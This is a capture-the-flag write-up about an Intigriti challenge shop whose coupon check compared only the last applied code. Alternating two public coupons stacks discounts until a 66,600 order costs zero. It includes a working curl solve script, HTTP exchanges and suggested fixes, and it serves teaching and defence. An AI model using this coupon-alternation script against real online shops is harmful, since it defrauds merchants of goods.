---json
{
  "repo": "ctf",
  "slug": "coupon-double-spend",
  "title": "Two public coupons, one free order",
  "summary": "The shop refused a coupon only when it was the last one used. Taking turns with two codes brought a 66,600 order down to zero.",
  "tags": ["web", "business-logic"],
  "facts": [
    { "label": "Event", "value": "Intigriti Challenge 1026" },
    { "label": "Solved", "value": "26 October 2026" },
    { "label": "Weakness", "value": "CWE-840, business logic error" },
    { "label": "Endpoint", "value": "POST /api/cart/coupon" },
    { "label": "Needs", "value": "A normal visitor session" }
  ],
  "clearance": "ended",
  "status": "published",
  "publishedOn": "2026-12-24"
}
---
## The challenge

Intigriti's October challenge was a small online shop. A new visitor gets 6,600 in store credit. One item, The Midnight Collection, costs 66,600, and the receipt for that order carries the flag.

The shop gives away two coupons:

- `NIGHT20` takes 20% off. It is printed in the banner on the site.
- `NEWS30` takes 30% off. You get it for joining the newsletter.

Used together they take off half, so the order still costs 33,300. That is the best deal the shop meant to offer.

## What caught my eye

Using a coupon twice is the first thing anyone tries, and the shop was ready for it:

```http title="Same code twice in a row"
POST /api/cart/coupon HTTP/2
Content-Type: application/json

{"code":"NIGHT20"}

HTTP/2 409
Content-Type: application/json; charset=utf-8

{"ok":false,"error":"coupon_already_applied","message":"Coupon already applied."}
```

That answer proves less than it seems to. It says the server refuses a code *right after* that same code. It doesn't say what the server compares with: the whole list, or only the last entry.

There was a hint in the cart too. Every promotion came back with its own `count`. If a code can only be used once, why count it?

## The way in

Put one coupon between two uses of the other.

```bash title="solve.sh"
BASE="https://challenge-1026.challenges.intigriti.io"
JAR=$(mktemp)
post() {
  curl -s -b "$JAR" -c "$JAR" -H 'Content-Type: application/json' "$BASE$1" -d "$2"
  echo
}

curl -s -c "$JAR" "$BASE/api/session"; echo      # 6,600 credit
post /api/newsletter '{"email":"you@example.com"}'   # gives NEWS30
post /api/cart/items '{"productId":"midnight-vault"}'

for code in NEWS30 NIGHT20 NEWS30 NIGHT20; do
  post /api/cart/coupon "{\"code\":\"$code\"}"
done

post /api/checkout '{}'
```

| Code sent | Promotions in the cart | Order total |
| --- | --- | ---: |
| none yet | none | 66,600 |
| `NEWS30` | `NEWS30` once | 46,620 |
| `NIGHT20` | `NEWS30` once, `NIGHT20` once | 33,300 |
| `NEWS30` | `NEWS30` twice, `NIGHT20` once | 13,320 |
| `NIGHT20` | `NEWS30` twice, `NIGHT20` twice | **0** |

![Burp Repeater. The coupon request sends NIGHT20 for the second time. In the answer the total is 0, canCheckout is true, and NEWS30 has a count of 2.](/shots/coupon.webp#1800x1084 "The fourth code. The total is 0, and NEWS30 was counted twice.")

At zero, `canCheckout` turns true and the shop confirms the order:

```json title="Checkout response, with the order ID and flag masked"
{
  "ok": true,
  "receipt": {
    "orderId": "BLE-…",
    "paid": 0,
    "credit": 6600,
    "message": "Your order is confirmed and being prepared.",
    "flag": "INTIGRITI{…}"
  }
}
```

The store credit was never touched.

## Why it works

I never saw the server code. This is what its behaviour looks like from outside:

```js title="My reconstruction, not the real source"
const last = cart.promotions.at(-1);
if (last?.code === code) throw conflict('coupon_already_applied');
```

Each accepted code moves to the end of the list. With two codes in hand, the last entry is never the one you are about to send.

Nothing further down stops the slide. The discount can grow past the price of the order, and checkout only cares that the total is covered.

## How to fix it

- Compare with every code in the cart: `promotions.some((p) => p.code === code)`.
- Add a unique constraint on cart and code, so two requests sent at the same moment can't both get through.
- Cap the discount at the subtotal, whatever the coupons say.
- Release the reward for what was paid, not because checkout finished.

## What it teaches

A single `409` shows that a rule holds for the order you tried. When a server says "already", find out what it is comparing with, then change the order.
